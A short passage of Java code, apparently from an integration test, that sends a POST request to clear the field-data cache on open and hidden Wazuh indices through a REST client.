        Request request = new Request("POST", "/wazuh-*,.wazuh-*/_cache/clear");
        request.addParameter("fielddata", "true");
        request.addParameter("expand_wildcards", "open,hidden");
        client().performRequest(request);
    }
}
